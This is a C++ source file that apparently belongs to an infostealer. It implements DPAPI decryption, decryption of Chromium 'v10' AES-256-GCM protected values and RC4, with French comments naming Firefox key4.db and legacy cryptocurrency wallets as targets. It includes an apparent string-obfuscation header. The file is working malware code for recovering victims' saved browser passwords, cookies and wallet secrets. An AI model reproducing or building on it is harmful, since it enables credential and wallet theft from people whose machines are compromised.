// util/crypto.cpp
#include "crypto.hpp"
#include "xstr.hpp"
#include <windows.h>
#include <wincrypt.h>
#include <openssl/evp.h>
#pragma comment(lib, "crypt32.lib")

namespace cr {

// ── DPAPI ─────────────────────────────────────────────────────────────────────
std::vector<uint8_t> decrypt_dpapi(const std::vector<uint8_t>& data) {
    if (data.empty()) return {};
    DATA_BLOB in{}, out{};
    in.pbData = const_cast<BYTE*>(data.data());
    in.cbData = static_cast<DWORD>(data.size());
    if (!CryptUnprotectData(&in, nullptr, nullptr,
                            nullptr, nullptr, 0, &out))
        return {};
    std::vector<uint8_t> result(out.pbData, out.pbData + out.cbData);
    // Zero avant free — données sensibles
    SecureZeroMemory(out.pbData, out.cbData);
    LocalFree(out.pbData);
    return result;
}

// ── AES-256-GCM (Chrome v10) ──────────────────────────────────────────────────
std::string decrypt_chromium_value(const std::vector<uint8_t>& key,
                                    const std::vector<uint8_t>& encrypted) {
    if (encrypted.empty()) return "";

    // Fallback legacy DPAPI (Chrome <80, pas de préfixe v10)
    if (encrypted.size() < 3 ||
        encrypted[0] != 'v' ||
        encrypted[1] != '1' ||
        encrypted[2] != '0') {
        auto dec = decrypt_dpapi(encrypted);
        return std::string(dec.begin(), dec.end());
    }

    // Layout : [v10 = 3B][IV = 12B][ciphertext][tag = 16B]
    if (encrypted.size() < 3 + 12 + 16 + 1) return "";
    if (key.size() != 32) return ""; // AES-256 : clé 32 bytes obligatoire

    const uint8_t* iv  = encrypted.data() + 3;
    const uint8_t* ct  = encrypted.data() + 3 + 12;
    int            ct_len = static_cast<int>(encrypted.size()) - 3 - 12 - 16;
    const uint8_t* tag = encrypted.data() + encrypted.size() - 16;

    if (ct_len <= 0) return "";

    EVP_CIPHER_CTX* ctx = EVP_CIPHER_CTX_new();
    if (!ctx) return "";

    std::string plain(ct_len, '\0');
    int len = 0, flen = 0;
    bool ok = false;

    if (EVP_DecryptInit_ex(ctx, EVP_aes_256_gcm(),
                           nullptr, nullptr, nullptr) == 1 &&
        EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_IVLEN,
                            12, nullptr) == 1 &&
        EVP_DecryptInit_ex(ctx, nullptr, nullptr,
                           key.data(), iv) == 1 &&
        EVP_DecryptUpdate(ctx,
                          reinterpret_cast<uint8_t*>(plain.data()),
                          &len, ct, ct_len) == 1 &&
        EVP_CIPHER_CTX_ctrl(ctx, EVP_CTRL_GCM_SET_TAG,
                            16, const_cast<uint8_t*>(tag)) == 1) {
        int r = EVP_DecryptFinal_ex(
                    ctx,
                    reinterpret_cast<uint8_t*>(plain.data()) + len,
                    &flen);
        ok = (r > 0);
    }

    EVP_CIPHER_CTX_free(ctx);
    if (!ok) return "";
    plain.resize(len + flen);
    return plain;
}

// ── RC4 ───────────────────────────────────────────────────────────────────────
// Utilisé pour Firefox key4.db (NSS) et certains wallets legacy
std::vector<uint8_t> rc4(std::vector<uint8_t> data,
                          const std::string& key) {
    if (key.empty() || data.empty()) return data;

    uint8_t S[256], T[256];
    for (int i = 0; i < 256; ++i) {
        S[i] = static_cast<uint8_t>(i);
        T[i] = static_cast<uint8_t>(key[i % key.size()]);
    }
    int j = 0;
    for (int i = 0; i < 256; ++i) {
        j = (j + S[i] + T[i]) % 256;
        std::swap(S[i], S[j]);
    }
    int i2 = 0; j = 0;
    for (auto& b : data) {
        i2 = (i2 + 1) % 256;
        j  = (j + S[i2]) % 256;
        std::swap(S[i2], S[j]);
        b ^= S[(S[i2] + S[j]) % 256];
    }
    return data;
}

} // namespace cr